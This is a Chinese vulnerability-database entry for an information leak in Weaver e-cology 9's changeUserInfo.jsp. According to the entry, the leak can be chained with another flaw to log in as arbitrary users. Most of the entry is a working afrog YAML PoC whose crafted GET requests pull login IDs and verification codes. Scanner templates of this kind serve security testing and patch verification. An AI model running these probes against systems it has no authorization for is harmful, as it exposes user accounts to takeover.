---
title: 'ecology-changeuserinfo-info-leak: 泛微 e-cology changeuserinfo 信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-changeuserinfo-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/8ho8Ep3n6WI-hRBQGXkdcsm6cBeYEKeEB508pJh1iigGiCRK4vNOpD7SQ-AmVqs_-vP7CJVQwCPH-9P7jhCNSzHfHluqzz9YOoApioFoxLZyOtI
references:
- https://0xf4n9x.github.io/weaver-ecology9-changeuserinfo-ofslogin.html
- https://www.cnblogs.com/pursue-security/p/17677361.html
- https://stack.chaitin.com/techblog/detail/90
- https://www.h3c.com/cn/d_202309/1931117_30003_0.htm
- https://github.com/A0WaQ4/Weaver_ofslogin_vul
- https://avd.aliyun.com/detail?id=AVD-2023-1668496
- https://cn-sec.com/archives/1763118.html
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdq10
- https://www.yingjikeji.cn/sys-nd/61.html
- https://blog.csdn.net/jupi8/article/details/152346407
---

# ecology-changeuserinfo-info-leak: 泛微 e-cology changeuserinfo 信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8ho8Ep3n6WI-hRBQGXkdcsm6cBeYEKeEB508pJh1iigGiCRK4vNOpD7SQ-AmVqs_-vP7CJVQwCPH-9P7jhCNSzHfHluqzz9YOoApioFoxLZyOtI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微e-cology9中存在信息泄露及任意用户登录漏洞，远程攻击者可利用两个漏洞组合任意登录系统中的用户

## PoC

```yaml
id: ecology-changeuserinfo-info-leak

info:
  name: 泛微 e-cology changeuserinfo 信息泄露
  author: Chaitin
  severity: high
  verified: true
  description: |-
    泛微e-cology9中存在信息泄露及任意用户登录漏洞，远程攻击者可利用两个漏洞组合任意登录系统中的用户
  reference:
    - https://mp.weixin.qq.com/s/Rhk7DaiL_YgqzaRwahDmjw
  solutions: 泛微e-cology9
  tags: ecology
  created: 2023/06/28

rules:
  r0:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=getLoginid&mobile=1
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"loginId":') && 
      response.body.bcontains(b'"status":"1"') &&
      !response.body.bcontains(b'"code":"-1"')
  r1:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=getLoginid&mobile=2
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"loginId":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
  r2:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=getLoginid&mobile=3
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"loginId":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
  r3:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=getLoginid&mobile=4
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"loginId":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
  r4:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=getLoginid&mobile=5
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"loginId":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
  r5:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=status&loginId=admin
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"code":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
  r6:
    request:
      method: GET
      path: /mobile/plugin/changeUserInfo.jsp?type=status&loginId=test
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'"code":') && 
      response.body.bcontains(b'"status":"1"')&&
      !response.body.bcontains(b'"code":"-1"')
expression: r0() || r1() || r2() || r3() || r4() || r5() || r6()
```

独立文件：[`pocs/2025/2025_ecology-changeuserinfo-info-leak-泛微-e-cology-changeuserinfo-信息泄露.yaml`](../../pocs/2025/2025_ecology-changeuserinfo-info-leak-泛微-e-cology-changeuserinfo-信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-changeuserinfo-info-leak.yaml
- https://0xf4n9x.github.io/weaver-ecology9-changeuserinfo-ofslogin.html
- https://www.cnblogs.com/pursue-security/p/17677361.html
- https://stack.chaitin.com/techblog/detail/90
- https://www.h3c.com/cn/d_202309/1931117_30003_0.htm
- https://github.com/A0WaQ4/Weaver_ofslogin_vul
- https://avd.aliyun.com/detail?id=AVD-2023-1668496
- https://cn-sec.com/archives/1763118.html
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdq10
- https://www.yingjikeji.cn/sys-nd/61.html
- https://blog.csdn.net/jupi8/article/details/152346407
